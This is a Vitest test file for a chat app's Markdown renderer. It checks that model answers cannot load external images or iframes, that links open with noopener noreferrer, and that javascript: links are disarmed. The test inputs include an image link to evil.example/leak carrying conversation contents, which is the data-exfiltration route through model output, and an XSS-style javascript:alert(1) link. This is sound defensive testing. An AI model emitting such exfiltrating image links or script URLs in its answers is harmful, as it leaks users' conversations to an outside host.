import { describe, expect, it } from 'vitest';
import { renderMarkdown } from '../markdown';

/**
 * D-065：模型回答的 Markdown 不產生會自動載入外部網址的元素（圖片外洩），連結開新分頁且不帶來源。
 */
describe('renderMarkdown（D-065）', () => {
  it('Markdown 圖片不轉成 <img>（不會自動載入外部網址）', () => {
    const html = renderMarkdown('看這張 ![秘密](https://evil.example/leak?d=對話內容)');
    expect(html).not.toContain('<img');
    expect(html).toContain('https://evil.example/leak');
  });

  it('原始 HTML 的 img／iframe 一律不會出現', () => {
    const html = renderMarkdown('<img src="https://evil.example/x.png"><iframe src="https://evil.example"></iframe>');
    expect(html).not.toMatch(/<img|<iframe/i);
  });

  it('連結開新分頁並加上 noopener noreferrer', () => {
    const html = renderMarkdown('參考 [官網](https://example.com) 與 https://example.org');
    const doc = new DOMParser().parseFromString(html, 'text/html');
    const links = Array.from(doc.querySelectorAll('a'));
    expect(links.length).toBe(2);
    for (const a of links) {
      expect(a.getAttribute('target')).toBe('_blank');
      expect(a.getAttribute('rel')).toContain('noopener');
      expect(a.getAttribute('rel')).toContain('noreferrer');
    }
  });

  it('javascript: 連結不會變成可點的連結', () => {
    // markdown-it 會拒絕 javascript: 網址，整段保留成純文字；重點是不能出現 <a href="javascript:…">
    const html = renderMarkdown('[按我](javascript:alert(1))');
    expect(html).not.toContain('<a');
    expect(html).not.toMatch(/href\s*=\s*["']?\s*javascript:/i);
  });

  it('程式碼區塊照常高亮', () => {
    const html = renderMarkdown('```python\nprint("hi")\n```');
    expect(html).toContain('<pre class="hljs">');
    expect(html).toContain('print');
  });
});
